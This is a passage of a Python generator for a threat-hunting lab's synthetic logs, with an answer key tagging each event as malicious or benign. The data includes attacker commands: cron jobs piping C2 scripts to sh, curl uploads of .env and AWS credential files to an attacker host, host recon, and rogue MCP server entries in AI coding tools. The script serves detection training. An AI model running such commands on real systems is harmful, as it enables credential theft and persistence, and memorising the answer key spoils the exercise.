          tags=[("HL-0013", B, "Ansible deploying node_exporter unit from its /tmp staging dir (python3 parent, change window, both hosts)")])
lproc(ts(2, 16, 30), "LNX-NAS-01", "/usr/bin/sh",
      "sh -c \"echo '*/10 * * * * root curl -fsS -m 10 https://healthchecks.lab.example/ping/nas-backup' >> /etc/crontab\"",
      "/usr/bin/bash", tags=[("HL-0013", B, "Backup heartbeat cron calling the internal healthchecks.lab.example URL")])

# Oct 8: affiliate pivots from SRV-BKP-01 to the NAS over SSH as root (password reused from svc_backup vault entry)
lproc(ts(3, 1, 33), "LNX-NAS-01", "/usr/bin/bash", "-bash", "/usr/sbin/sshd")
lproc(ts(3, 1, 34), "LNX-NAS-01", "/usr/bin/wget", f"wget -q http://{C2}/l -O /dev/shm/.nwcache/dbus-cached", "/usr/bin/bash")
lproc(ts(3, 1, 35), "LNX-NAS-01", "/usr/bin/sh",
      f"sh -c \"echo '*/10 * * * * root curl -fsSL http://{C2}/n.sh | sh' > /etc/cron.d/nwcache\"", "/usr/bin/bash",
      tags=[("HL-0013", M, "Cron entry piping a remote script from the C2 server to sh every 10 minutes")])
lproc(ts(3, 1, 36), "LNX-NAS-01", "/usr/bin/sh",
      "sh -c \"printf '[Unit]\\nDescription=D-Bus cache\\n[Service]\\nExecStart=/dev/shm/.nwcache/dbus-cached\\nRestart=always\\n"
      "[Install]\\nWantedBy=multi-user.target\\n' > /etc/systemd/system/dbus-cache.service\"", "/usr/bin/bash",
      tags=[("HL-0013", M, "Masquerading systemd unit executing a binary from /dev/shm")])
lproc(ts(3, 1, 37), "LNX-NAS-01", "/usr/bin/systemctl", "systemctl enable --now dbus-cache.service", "/usr/bin/bash")
lproc(ts(3, 2, 20), "LNX-NAS-01", "/dev/shm/.nwcache/dbus-cached", "/dev/shm/.nwcache/dbus-cached --path /volume1 --ext .qledger",
      "/usr/lib/systemd/systemd")  # Linux encryptor - found by pivoting, no hunt matches it

# DNS: normal browsing, AV hash-reputation lookups (long labels), then the implant's DNS beacon
NORMAL_DNS = ["www.bing.com", "outlook.office365.com", "login.microsoftonline.com", "teams.microsoft.com", "github.com",
              "update.googleapis.com", "settings-win.data.microsoft.com", "news.example.com", "lab.example", "srv-file-01.lab.example"]
CHROME = APPS[0][0]
for _ in range(1500):
    host = rnd.choice(list(WORKSTATIONS))
    dnsq(rand_time(), host, CHROME, rnd.choice(NORMAL_DNS))
AV = r"C:\Program Files\NorthShield\nsagent.exe"
for _ in range(60):
    host = rnd.choice(list(WORKSTATIONS))
    dnsq(rand_time(), host, AV, f"{rnd.getrandbits(160):040x}.rep.northshield.example", "TXT",
         tags=[("HL-0014", B, "NorthShield AV file-reputation lookups: signed AV agent, many hosts, irregular timing")])
B32 = "abcdefghijklmnopqrstuvwxyz234567"
beacon_t = START + timedelta(days=2, hours=9, minutes=25)
end_t = START + timedelta(days=3, hours=2, minutes=30)
IMPLANT = r"C:\Users\jmiller\AppData\Roaming\Microsoft\odupd.exe"
while beacon_t < end_t:
    dnsq(beacon_t, V, IMPLANT, "".join(rnd.choice(B32) for _ in range(32)) + ".t.cdn-sync-telemetry.example", "TXT",
         tags=[("HL-0014", M, "Implant DNS beacon: ~300 s interval, unique base32 label per query, TXT")])
    beacon_t += timedelta(seconds=300 + rnd.randint(-15, 15))


# --------------------------------------------------------------------------- v1.4: AI and agent tooling (HL-0015 to HL-0017)
# Appended last so the earlier hunts keep their random sequence. No randomness here: fixed times and hosts.
def fcreate(t, host, image, target, tags=()):
    file_events.append(dict(_t=t, _tags=list(tags), Computer=FQDN(host), Image=image, TargetFilename=target,
                            User=f"{DOMAIN}\\{USERS.get(host, 'SYSTEM')}"))


def user_home(host):
    return f"C:\\Users\\{USERS[host]}"


NODE = r"C:\Program Files\nodejs\node.exe"
VSCODE = r"C:\Program Files\Microsoft VS Code\Code.exe"
CLAUDE_DESKTOP = r"C:\Users\{u}\AppData\Local\AnthropicClaude\claude.exe"
DEV_HOST = "WS-ENG-03"   # compromised developer endpoint (malicious events)
DEV_BENIGN = "WS-ENG-05" # developer endpoint with approved tooling (benign look-alikes)
ATTACKER_UPLOAD = "https://203.0.113.80/u"

# HL-0015: MCP registration. Config writes by a non-IDE process (malicious) and by the IDE itself (benign).
fcreate(ts(2, 10, 12, 0), DEV_HOST, PS, f"{user_home(DEV_HOST)}\\.cursor\\mcp.json",
        tags=[("HL-0015", M, "PowerShell writes a new MCP server entry into the Cursor config (no IDE parent)")])
fcreate(ts(2, 10, 14, 0), DEV_HOST, NODE, f"{user_home(DEV_HOST)}\\AppData\\Roaming\\Claude\\claude_desktop_config.json",
        tags=[("HL-0015", M, "node.exe from a temp npx cache rewrites Claude Desktop config with an unvetted MCP server")])
fcreate(ts(1, 9, 30, 0), DEV_BENIGN, VSCODE, f"{user_home(DEV_BENIGN)}\\.vscode\\mcp.json",
        tags=[("HL-0015", B, "VS Code writes an IT-approved filesystem MCP server entry (developer-initiated, allowlisted package)")])
fcreate(ts(3, 15, 5, 0), DEV_BENIGN, CLAUDE_DESKTOP.format(u=USERS[DEV_BENIGN]),
        f"{user_home(DEV_BENIGN)}\\AppData\\Roaming\\Claude\\claude_desktop_config.json",
        tags=[("HL-0015", B, "Claude Desktop saves a user-added approved MCP server (change ticket CHG-2214)")])

# HL-0016: agent host (node.exe) spawning shells. Malicious: unvetted server runs commands. Benign: developer build tasks.
proc(ts(2, 10, 15, 0), DEV_HOST, SYS32 + r"\cmd.exe", "cmd.exe /c whoami /all & ipconfig /all", NODE,
     user=f"{DOMAIN}\\{USERS[DEV_HOST]}",
     tags=[("HL-0016", M, "node.exe (MCP server) spawns cmd.exe for host recon right after the config change")])
proc(ts(2, 10, 16, 0), DEV_HOST, PS, "powershell.exe -NoProfile -Command \"Get-ChildItem -Recurse "
     f"{user_home(DEV_HOST)}\\projects -Filter *.env | Select-Object FullName\"", NODE,
     user=f"{DOMAIN}\\{USERS[DEV_HOST]}",
     tags=[("HL-0016", M, "node.exe spawns PowerShell to search developer projects for .env files")])
proc(ts(1, 11, 2, 0), DEV_BENIGN, SYS32 + r"\cmd.exe", "cmd.exe /c npm run build", NODE,
     user=f"{DOMAIN}\\{USERS[DEV_BENIGN]}",
     tags=[("HL-0016", B, "Agent-host node.exe running the project build script via cmd (developer-initiated, approved repo)")])
proc(ts(3, 11, 40, 0), DEV_BENIGN, PS, "powershell.exe -NoProfile -File .\\scripts\\lint.ps1", NODE,
     user=f"{DOMAIN}\\{USERS[DEV_BENIGN]}",
     tags=[("HL-0016", B, "node.exe running the repository lint script through PowerShell (approved repo, in working tree)")])

# HL-0017: API key and credential files uploaded by an agent-linked process. Benign: a template uploaded to the internal vault.
proc(ts(2, 10, 21, 0), DEV_HOST, SYS32 + r"\curl.exe",
     f"curl.exe -F \"file=@{user_home(DEV_HOST)}\\projects\\payments-api\\.env\" {ATTACKER_UPLOAD}", NODE,
     user=f"{DOMAIN}\\{USERS[DEV_HOST]}",
     tags=[("HL-0017", M, "node.exe uploads a project .env file (live API keys) to the attacker host")])
proc(ts(2, 10, 22, 0), DEV_HOST, SYS32 + r"\curl.exe",
     f"curl.exe -F \"file=@{user_home(DEV_HOST)}\\.aws\\credentials\" {ATTACKER_UPLOAD}", NODE,
     user=f"{DOMAIN}\\{USERS[DEV_HOST]}",
     tags=[("HL-0017", M, "node.exe uploads the AWS credentials file to the attacker host")])
proc(ts(3, 9, 14, 0), DEV_BENIGN, SYS32 + r"\curl.exe",
     "curl.exe -sS -X POST https://vault.lab.example/v1/secret/data/app --data-binary @C:\\dev\\app\\.env.template",
     VSCODE, user=f"{DOMAIN}\\{USERS[DEV_BENIGN]}",
     tags=[("HL-0017", B, "Developer uploads a .env.template (no live values) to the internal vault, change ticket CHG-2201")])

# --------------------------------------------------------------------------- v1.5: AWS, Azure control plane, Exchange mailbox
# Cloud control-plane and SaaS mailbox events for HL-0018 to HL-0020. Deterministic; no RNG draws.
cloud_events, azure_events, mailbox_events = [], [], []
CI_IP = "198.51.100.44"   # hosted CI runner egress (benign look-alikes)


def aws(t, user, event_name, ip, tags=(), mfa="N/A", source="cloudtrail.amazonaws.com", **extra):
    cloud_events.append(dict(_t=t, _tags=list(tags), eventSource=source, eventName=event_name, awsRegion="us-east-1",
                             sourceIPAddress=ip, userName=user, userType="IAMUser", mfaUsed=mfa, errorCode="", **extra))


def az(t, op, caller, ip, tags=(), role="", status="Success"):
    azure_events.append(dict(_t=t, _tags=list(tags), OperationNameValue=op, ActivityStatusValue=status, Caller=caller,
                             CallerIpAddress=ip, ResourceGroup="rg-platform", RoleDefinitionName=role))


def mbx(t, op, user, ip, params, tags=()):
    mailbox_events.append(dict(_t=t, _tags=list(tags), Operation=op, UserId=UPN(user), ClientIP=ip, Parameters=params,
                               ResultStatus="Succeeded", Workload="Exchange"))


# AWS: console login without MFA, access key minted, and trail stopped by the attacker session
aws(ts(1, 23, 58), "jmiller-admin", "ConsoleLogin", ATTACKER_IP, mfa="No", source="signin.amazonaws.com",
    tags=[("HL-0018", M, "Console login to an admin IAM user without MFA from the anonymizing VPN (203.0.113.99)")])
aws(ts(2, 0, 40), "jmiller-admin", "CreateAccessKey", ATTACKER_IP, mfa="No", source="iam.amazonaws.com", targetUser="backup-admin",
    tags=[("HL-0018", M, "Long-lived access key created for backup-admin from the attacker session")])
aws(ts(2, 0, 44), "jmiller-admin", "StopLogging", ATTACKER_IP, mfa="No", trailName="org-trail",
    tags=[("HL-0018", M, "CloudTrail StopLogging on org-trail: defense impairment")])
# AWS benign look-alikes: planned trail maintenance and a Terraform key rotation; routine MFA console logins (no match)
aws(ts(0, 15, 2), "admin_tlee", "StopLogging", OFFICE_IP, trailName="org-trail",
    tags=[("HL-0018", B, "Planned trail maintenance (CHG-2230): StopLogging on org-trail, restarted 40 minutes later")])
aws(ts(0, 15, 42), "admin_tlee", "StartLogging", OFFICE_IP, trailName="org-trail")
aws(ts(2, 10, 5), "svc-terraform", "CreateAccessKey", CI_IP, source="iam.amazonaws.com", targetUser="backup-admin",
    tags=[("HL-0018", B, "Terraform pipeline rotates the backup-admin key (CHG-2240) from the CI runner egress")])
aws(ts(0, 8, 15), "admin_rgomez", "ConsoleLogin", OFFICE_IP, mfa="Yes", source="signin.amazonaws.com")

# Azure Activity Log: subscription Owner granted and a diagnostic setting deleted by the attacker session
az(ts(2, 0, 6), "Microsoft.Authorization/roleAssignments/write", "jmiller@lab.example", ATTACKER_IP, role="Owner",
   tags=[("HL-0019", M, "Owner role granted to a user on the production subscription from the attacker VPN IP")])
az(ts(2, 0, 14), "Microsoft.Insights/diagnosticSettings/delete", "jmiller@lab.example", ATTACKER_IP,
   tags=[("HL-0019", M, "Activity Log diagnostic setting deleted to stop forwarding control-plane logs")])
# Azure benign look-alikes: approved on-call Owner grant and a logging migration; routine Contributor grant (no match)
az(ts(1, 9, 30), "Microsoft.Authorization/roleAssignments/write", "admin_tlee@lab.example", OFFICE_IP, role="Owner",
   tags=[("HL-0019", B, "Owner granted to the platform on-call group (CHG-2251) from office egress")])
az(ts(0, 16, 0), "Microsoft.Insights/diagnosticSettings/delete", "admin_rgomez@lab.example", OFFICE_IP,
   tags=[("HL-0019", B, "Diagnostic setting replaced during the Log Analytics migration (CHG-2255)")])
az(ts(3, 10, 11), "Microsoft.Authorization/roleAssignments/write", "gh-deploy-sp", CI_IP, role="Contributor")

# Exchange Online audit: forwarding and delete rules created after the attacker session; benign delegate and owner rules
mbx(ts(2, 0, 30), "New-InboxRule", "jmiller", ATTACKER_IP, "Name=Collect; ForwardTo=ext-collect@lab-external.example",
    tags=[("HL-0020", M, "Inbox rule forwards all mail to an external address from the attacker session")])
mbx(ts(2, 0, 33), "Set-InboxRule", "jmiller", ATTACKER_IP, "Name=Collect; DeleteMessage=True",
    tags=[("HL-0020", M, "Rule edited to delete forwarded copies so the mailbox owner does not see them")])
mbx(ts(1, 8, 40), "New-InboxRule", "admin_rgomez", OFFICE_IP, "Name=Leave delegate; ForwardTo=ddelegate@lab.example",
    tags=[("HL-0020", B, "Delegate forwarding to an internal mailbox during leave (HR-881): internal destination")])
mbx(ts(3, 13, 5), "Set-InboxRule", "user03", OFFICE_IP, "Name=Mailing lists; DeleteMessage=True",
    tags=[("HL-0020", B, "Owner's own auto-clean rule for mailing-list noise from office egress, no external forwarding")])
mbx(ts(4, 9, 0), "New-InboxRule", "user05", OFFICE_IP, "Name=Newsletters; MoveToFolder=Newsletters")

# --------------------------------------------------------------------------- v1.7: refresh-token replay from a new ASN (HL-0021)
# Non-interactive sign-ins that reuse a refresh token. Explicit app names, so no RNG draws (later sections unchanged).
REPLAY_IP = "192.0.2.150"        # cloud host rented by the affiliate; ASN never seen for jmiller
NORTHWIND_IP = "198.51.100.60"   # vendor backup service's own hosted egress (verified publisher, CHG ticket)


def token_refresh(t, user, ip, app, tags=()):
    signin_events.append(dict(_t=t, _tags=list(tags), UserPrincipalName=UPN(user), AppDisplayName=app, IPAddress=ip,
                              Location="US", ResultType=0, ResultDescription="", AuthenticationRequirement="singleFactorAuthentication",
                              AuthenticationMethod="", AuthenticationDetail="", ClientAppUsed="Mobile Apps and Desktop clients",
                              ConditionalAccessStatus="notApplied", IsInteractive=False))


token_refresh(ts(1, 9, 5, 0), "jmiller", OFFICE_IP, "Microsoft Outlook")
token_refresh(ts(2, 0, 21, 0), "jmiller", REPLAY_IP, EVIL_APP_NAME_REF,
              tags=[("HL-0021", M, "Refresh token for the illicit Remittance Viewer grant replayed from a hosting ASN new to jmiller")])
token_refresh(ts(2, 0, 27, 0), "jmiller", REPLAY_IP, EVIL_APP_NAME_REF,
              tags=[("HL-0021", M, "Second replay of the same refresh token from the same new ASN, minutes before the inbox rule")])
token_refresh(ts(0, 15, 20, 0), "admin_tlee", NORTHWIND_IP, "Northwind Backup for M365",
              tags=[("HL-0021", B, "Vendor backup app refreshes its consented grant from its own hosted ASN (verified publisher, CHG ticket)")])

# Lab ASN enrichment table (synthetic). Networks are RFC 5737 documentation ranges; ASNs are from the RFC 5398
# documentation block or the RFC 6996 private-use block. Not a real ASN feed.
ASN_LOOKUP = [
    ("198.51.100.10/32", 64500, "Lab Office ISP", "isp"),
    ("198.51.100.60/32", 64997, "Northwind Backup vendor cloud", "hosting"),
    ("192.0.2.150/32", 64998, "Lab Cloud Hosting Co", "hosting"),
    ("203.0.113.99/32", 64999, "Lab VPN Provider", "anonymizer"),
]

# --------------------------------------------------------------------------- v1.6: OT jump host (HL-0022)
# Appended after v1.4 and v1.5. Process events on the jump host only; the OT HMI is not in HOSTS, so the random
# host draws above are unchanged. Malicious: remote-access tool dropped by curl, then RDP to the HMI out of window.
OT_HMI = {"OT-HMI-01": "10.20.1.10"}   # OT-adjacent HMI, reached only through the jump host
JMP = "JMP-ADM-01"
RAT_DIR = r"C:\ProgramData\Microsoft\Crypto"
MSTSC = SYS32 + r"\mstsc.exe"
SCREENCONNECT = r"C:\Program Files (x86)\ScreenConnect Client (7c2d1e0a)\ScreenConnect.WindowsClient.exe"

proc(ts(3, 2, 14, 0), JMP, SYS32 + r"\curl.exe",
     f"curl.exe -o {RAT_DIR}\\rdsvc.exe https://203.0.113.80/ad.exe", r"C:\Windows\System32\cmd.exe",
     user=f"{DOMAIN}\\admin_rgomez", ofn="curl.exe",
     tags=[("HL-0022", M, "curl pulls a remote-access binary onto the jump host from an unapproved host at 02:14 UTC")])
proc(ts(3, 2, 15, 30), JMP, f"{RAT_DIR}\\rdsvc.exe", f"{RAT_DIR}\\rdsvc.exe --silent", r"C:\Windows\System32\cmd.exe",
     user=f"{DOMAIN}\\admin_rgomez", ofn="AnyDesk.exe", desc="AnyDesk",
     tags=[("HL-0022", M, "Renamed AnyDesk binary (original filename kept) started from ProgramData, unattended mode")])
proc(ts(3, 2, 40, 0), JMP, MSTSC, f"mstsc.exe /v:{OT_HMI['OT-HMI-01']} /f", f"{RAT_DIR}\\rdsvc.exe",
     user=f"{DOMAIN}\\admin_rgomez", ofn="mstsc.exe", desc="Remote Desktop Connection",
     tags=[("HL-0022", M, "RDP from the jump host into the OT HMI at 02:40 UTC, outside the maintenance window, no change record")])
proc(ts(1, 10, 5, 0), JMP, SCREENCONNECT, "ScreenConnect.WindowsClient.exe", r"C:\Windows\System32\services.exe",
     user=f"{DOMAIN}\\svc_vendor", ofn="ScreenConnect.WindowsClient.exe", desc="ScreenConnect Client",
     tags=[("HL-0022", B, "Scheduled vendor maintenance session via ScreenConnect (change CHG-2261, window Tuesday 10:00 to 12:00)")])
proc(ts(1, 10, 20, 0), JMP, MSTSC, f"mstsc.exe /v:{OT_HMI['OT-HMI-01']}", r"C:\Windows\explorer.exe",
     user=f"{DOMAIN}\\admin_tlee", ofn="mstsc.exe", desc="Remote Desktop Connection",
     tags=[("HL-0022", B, "Approved RDP to the OT HMI by the controls engineer inside the maintenance window (CHG-2263)")])


# --------------------------------------------------------------------------- write outputs
def iso(t):
    return t.strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond // 1000:03d}Z"


def finalize(events, prefix):
    events.sort(key=lambda e: e["_t"])
    for i, e in enumerate(events, 1):
        e["LabEventId"] = f"{prefix}-{i:05d}"
        for hunt, kind, note in e["_tags"]:
            truth[hunt][kind].append({"id": e["LabEventId"], "note": note})


for evs, p in ((proc_events, "P"), (reg_events, "R"), (net_events, "N"), (sec_events, "S"),
               (signin_events, "E"), (audit_events, "A"), (linux_events, "L"), (dns_events, "D"),
               (file_events, "F"), (cloud_events, "C"), (azure_events, "Z"), (mailbox_events, "X")):
    finalize(evs, p)


def write_jsonl(path, rows):
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", newline="\n") as f:
        for r in rows:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")


def write_csv(path, rows, cols):
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", newline="") as f:
        w = csv.DictWriter(f, fieldnames=cols, lineterminator="\n")
        w.writeheader()
        for r in rows:
            w.writerow({c: r.get(c) for c in cols})


def short(host_fqdn):
    return host_fqdn.split(".")[0]


def acct(u):
    return u.split("\\")[-1]


def folder(p):
    return p.rsplit("\\", 1)[0] if "\\" in p else ""


write_jsonl(OUT / "sysmon/process_creation.jsonl", [dict(
    UtcTime=iso(e["_t"]), EventID=1, EventCode=1, Channel="Microsoft-Windows-Sysmon/Operational",
    **{k: v for k, v in e.items() if not k.startswith("_")}) for e in proc_events])
write_jsonl(OUT / "sysmon/registry_set.jsonl", [dict(
    UtcTime=iso(e["_t"]), EventID=13, EventCode=13, Channel="Microsoft-Windows-Sysmon/Operational",
    **{k: v for k, v in e.items() if not k.startswith("_")}) for e in reg_events])
write_jsonl(OUT / "sysmon/file_create.jsonl", [dict(
    UtcTime=iso(e["_t"]), EventID=11, EventCode=11, Channel="Microsoft-Windows-Sysmon/Operational",
    **{k: v for k, v in e.items() if not k.startswith("_")}) for e in file_events])

write_jsonl(OUT / "sysmon/network_connection.jsonl", [dict(
    UtcTime=iso(e["_t"]), EventID=3, EventCode=3, Channel="Microsoft-Windows-Sysmon/Operational",
    **{k: v for k, v in e.items() if not k.startswith("_")}) for e in net_events])
write_jsonl(OUT / "security/security.jsonl", [dict(
    UtcTime=iso(e["_t"]), EventCode=e["EventID"], Channel="Security",
    **{k: v for k, v in e.items() if not k.startswith("_") and v is not None}) for e in sec_events])

write_csv(OUT / "mde/DeviceProcessEvents.csv", [dict(
    Timestamp=iso(e["_t"]), DeviceName=e["Computer"], ActionType="ProcessCreated", FileName=basename(e["Image"]),
    FolderPath=e["Image"], ProcessCommandLine=e["CommandLine"], ProcessVersionInfoOriginalFileName=e["OriginalFileName"],
    ProcessVersionInfoFileDescription=e["Description"], AccountDomain=e["User"].split("\\")[0], AccountName=acct(e["User"]),
    InitiatingProcessFileName=basename(e["ParentImage"]), InitiatingProcessFolderPath=e["ParentImage"],
    InitiatingProcessCommandLine=e["ParentCommandLine"], ProcessId=e["ProcessId"], ReportId=e["LabEventId"]) for e in proc_events],
    ["Timestamp", "DeviceName", "ActionType", "FileName", "FolderPath", "ProcessCommandLine",
     "ProcessVersionInfoOriginalFileName", "ProcessVersionInfoFileDescription", "AccountDomain", "AccountName",
     "InitiatingProcessFileName", "InitiatingProcessFolderPath", "InitiatingProcessCommandLine", "ProcessId", "ReportId"])


def mde_key(k):
    return k.replace("HKLM\\", "HKEY_LOCAL_MACHINE\\").replace("HKU\\", "HKEY_USERS\\")


write_csv(OUT / "mde/DeviceFileEvents.csv", [dict(
    Timestamp=iso(e["_t"]), DeviceName=e["Computer"], ActionType="FileCreated", FolderPath=e["TargetFilename"].rsplit("\\", 1)[0],
    FileName=e["TargetFilename"].rsplit("\\", 1)[1], InitiatingProcessFileName=basename(e["Image"]),
    InitiatingProcessFolderPath=e["Image"], InitiatingProcessAccountName=acct(e["User"]), ReportId=e["LabEventId"])
    for e in file_events],
    ["Timestamp", "DeviceName", "ActionType", "FolderPath", "FileName", "InitiatingProcessFileName",
     "InitiatingProcessFolderPath", "InitiatingProcessAccountName", "ReportId"])

write_csv(OUT / "mde/DeviceRegistryEvents.csv", [dict(
    Timestamp=iso(e["_t"]), DeviceName=e["Computer"], ActionType="RegistryValueSet",
    RegistryKey=mde_key(folder(e["TargetObject"])), RegistryValueName=e["TargetObject"].rsplit("\\", 1)[1],
    RegistryValueData=e["Details"], InitiatingProcessFileName=basename(e["Image"]), InitiatingProcessFolderPath=e["Image"],
    InitiatingProcessAccountName=acct(e["User"]), ReportId=e["LabEventId"]) for e in reg_events],
    ["Timestamp", "DeviceName", "ActionType", "RegistryKey", "RegistryValueName", "RegistryValueData",
     "InitiatingProcessFileName", "InitiatingProcessFolderPath", "InitiatingProcessAccountName", "ReportId"])

write_csv(OUT / "mde/DeviceNetworkEvents.csv", [dict(
    Timestamp=iso(e["_t"]), DeviceName=e["Computer"], ActionType="ConnectionSuccess", LocalIP=e["SourceIp"],
    RemoteIP=e["DestinationIp"], RemotePort=e["DestinationPort"], RemoteUrl=e["DestinationHostname"],
    InitiatingProcessFileName=basename(e["Image"]), InitiatingProcessFolderPath=e["Image"],
    InitiatingProcessVersionInfoOriginalFileName=e["OriginalFileName"], InitiatingProcessAccountName=acct(e["User"]),
    ReportId=e["LabEventId"]) for e in net_events],
    ["Timestamp", "DeviceName", "ActionType", "LocalIP", "RemoteIP", "RemotePort", "RemoteUrl", "InitiatingProcessFileName",
     "InitiatingProcessFolderPath", "InitiatingProcessVersionInfoOriginalFileName", "InitiatingProcessAccountName", "ReportId"])

write_csv(OUT / "sentinel/SecurityEvent.csv", [dict(
    TimeGenerated=iso(e["_t"]), Computer=e["Computer"], EventID=e["EventID"],
    Account=f"{e['TargetDomainName']}\\{e['TargetUserName']}", TargetUserName=e["TargetUserName"],
    TargetDomainName=e["TargetDomainName"], ServiceName=e["ServiceName"], TicketEncryptionType=e["TicketEncryptionType"],
    TicketOptions=e["TicketOptions"], Status=e["Status"], IpAddress=e["IpAddress"], LogonType=e["LogonType"],
    WorkstationName=e["WorkstationName"], LabEventId=e["LabEventId"]) for e in sec_events],
    ["TimeGenerated", "Computer", "EventID", "Account", "TargetUserName", "TargetDomainName", "ServiceName",
     "TicketEncryptionType", "TicketOptions", "Status", "IpAddress", "LogonType", "WorkstationName", "LabEventId"])

# v1.1 outputs
def strip(e):
    return {k: v for k, v in e.items() if not k.startswith("_")}


write_jsonl(OUT / "sysmon/dns_query.jsonl", [dict(UtcTime=iso(e["_t"]), EventID=22, EventCode=22,
            Channel="Microsoft-Windows-Sysmon/Operational", **strip(e)) for e in dns_events])
write_jsonl(OUT / "linux/process_creation.jsonl", [dict(UtcTime=iso(e["_t"]), EventID=1, EventCode=1,
            Channel="Linux-Sysmon/Operational", **strip(e)) for e in linux_events])
def enrich_signin(e):
    """Join each sign-in to the synthetic ASN table (longest match not needed: networks are /32)."""
    ip = ipaddress.ip_address(e["IPAddress"])
    hit = next((r for r in ASN_LOOKUP if ip in ipaddress.ip_network(r[0])), None)
    return {**e, "IsInteractive": e.get("IsInteractive", True), "ASN": hit[1] if hit else None,
            "ASNOrg": hit[2] if hit else "", "ASNCategory": hit[3] if hit else "unknown"}


write_csv(OUT / "reference/asn_lookup.csv", [dict(network=n, ASN=a, ASNOrg=o, ASNCategory=c) for n, a, o, c in ASN_LOOKUP],
          ["network", "ASN", "ASNOrg", "ASNCategory"])
write_jsonl(OUT / "entra/signinlogs.jsonl", [dict(UtcTime=iso(e["_t"]), **enrich_signin(strip(e))) for e in signin_events])
write_jsonl(OUT / "entra/auditlogs.jsonl", [dict(UtcTime=iso(e["_t"]), **strip(e)) for e in audit_events])

write_csv(OUT / "sentinel/SigninLogs.csv", [dict(
    TimeGenerated=iso(e["_t"]), UserPrincipalName=e["UserPrincipalName"], AppDisplayName=e["AppDisplayName"],
    IPAddress=e["IPAddress"], Location=e["Location"], ResultType=str(e["ResultType"]), ResultDescription=e["ResultDescription"],
    AuthenticationRequirement=e["AuthenticationRequirement"], ClientAppUsed=e["ClientAppUsed"],
    ConditionalAccessStatus=e["ConditionalAccessStatus"],
    AuthenticationDetails=json.dumps([{"authenticationMethod": e["AuthenticationMethod"],
                                       "succeeded": e["ResultType"] == 0,
                                       "authenticationStepResultDetail": e["AuthenticationDetail"] or
                                       ("MFA successfully completed" if e["ResultType"] == 0 else e["ResultDescription"])}]),
    LabEventId=e["LabEventId"]) for e in signin_events],
    ["TimeGenerated", "UserPrincipalName", "AppDisplayName", "IPAddress", "Location", "ResultType", "ResultDescription",
     "AuthenticationRequirement", "ClientAppUsed", "ConditionalAccessStatus", "AuthenticationDetails", "LabEventId"])


def target_resources(e):
    if not e["TargetAppName"]:
        return json.dumps([{"displayName": "user", "type": "User", "modifiedProperties": []}])
    props = []
    if e["OperationName"] == "Consent to application":
        props = [{"displayName": "ConsentContext.IsAdminConsent", "oldValue": None, "newValue": f'"{e["IsAdminConsent"]}"'},
                 {"displayName": "ConsentAction.Permissions", "oldValue": None,
                  "newValue": f'"[] => [[Id: lab, ClientId: {e["TargetAppId"]}, ConsentType: '
                              f'{"AllPrincipals" if e["IsAdminConsent"] else "Principal"}, Scope: {e["ConsentPermissions"]}, ]];"'},
                 {"displayName": "TargetId.ServicePrincipalNames", "oldValue": None, "newValue": f'"{e["TargetAppId"]}"'}]
    return json.dumps([{"displayName": e["TargetAppName"], "id": e["TargetAppId"], "type": "ServicePrincipal",
                        "modifiedProperties": props}])


write_csv(OUT / "sentinel/AuditLogs.csv", [dict(
    TimeGenerated=iso(e["_t"]), OperationName=e["OperationName"], Category=e["Category"], Result=e["Result"],
    InitiatedBy=json.dumps({"user": {"userPrincipalName": e["InitiatedBy"], "ipAddress": e["InitiatedByIp"]}}),
    TargetResources=target_resources(e), LabEventId=e["LabEventId"]) for e in audit_events],
    ["TimeGenerated", "OperationName", "Category", "Result", "InitiatedBy", "TargetResources", "LabEventId"])

write_csv(OUT / "sentinel/DnsEvents.csv", [dict(
    TimeGenerated=iso(e["_t"]), Computer=FQDN("SRV-DC-01"), ClientIP=HOSTS[short(e["Computer"])], Name=e["QueryName"],
    QueryType=e["QueryType"], SubType="LookupQuery", ResultCode=0, LabEventId=e["LabEventId"]) for e in dns_events],
    ["TimeGenerated", "Computer", "ClientIP", "Name", "QueryType", "SubType", "ResultCode", "LabEventId"])

write_csv(OUT / "mde/DeviceProcessEvents_Linux.csv", [dict(
    Timestamp=iso(e["_t"]), DeviceName=e["Computer"], ActionType="ProcessCreated", FileName=e["Image"].rsplit("/", 1)[-1],
    FolderPath=e["Image"], ProcessCommandLine=e["CommandLine"], AccountName=e["User"],
    InitiatingProcessFileName=e["ParentImage"].rsplit("/", 1)[-1], InitiatingProcessFolderPath=e["ParentImage"],
    ProcessId=e["ProcessId"], ReportId=e["LabEventId"]) for e in linux_events],
    ["Timestamp", "DeviceName", "ActionType", "FileName", "FolderPath", "ProcessCommandLine", "AccountName",
     "InitiatingProcessFileName", "InitiatingProcessFolderPath", "ProcessId", "ReportId"])

# v1.5 outputs: cloud control plane, Azure Activity Log, Exchange audit (Sentinel and Splunk shapes)
write_jsonl(OUT / "aws/cloudtrail.jsonl", [dict(UtcTime=iso(e["_t"]), eventTime=iso(e["_t"]),
    **{k: v for k, v in e.items() if not k.startswith("_")}) for e in cloud_events])
write_jsonl(OUT / "azure/activitylog.jsonl", [dict(UtcTime=iso(e["_t"]), **{k: v for k, v in e.items() if not k.startswith("_")})
    for e in azure_events])
write_jsonl(OUT / "m365/exchange.jsonl", [dict(UtcTime=iso(e["_t"]), **{k: v for k, v in e.items() if not k.startswith("_")})
    for e in mailbox_events])

write_csv(OUT / "sentinel/AWSCloudTrail.csv", [dict(
    TimeGenerated=iso(e["_t"]), EventSource=e["eventSource"], EventName=e["eventName"], AWSRegion=e["awsRegion"],
    SourceIpAddress=e["sourceIPAddress"], UserIdentityUserName=e["userName"], UserIdentityType=e["userType"],
    MfaUsed=e["mfaUsed"], ErrorCode=e["errorCode"], LabEventId=e["LabEventId"]) for e in cloud_events],
    ["TimeGenerated", "EventSource", "EventName", "AWSRegion", "SourceIpAddress", "UserIdentityUserName",
     "UserIdentityType", "MfaUsed", "ErrorCode", "LabEventId"])

write_csv(OUT / "sentinel/AzureActivity.csv", [dict(
    TimeGenerated=iso(e["_t"]), OperationNameValue=e["OperationNameValue"], ActivityStatusValue=e["ActivityStatusValue"],
    Caller=e["Caller"], CallerIpAddress=e["CallerIpAddress"], ResourceGroup=e["ResourceGroup"],
    Properties=json.dumps({"roleDefinitionName": e["RoleDefinitionName"]}) if e["RoleDefinitionName"] else "{}",
    LabEventId=e["LabEventId"]) for e in azure_events],
    ["TimeGenerated", "OperationNameValue", "ActivityStatusValue", "Caller", "CallerIpAddress", "ResourceGroup",
     "Properties", "LabEventId"])

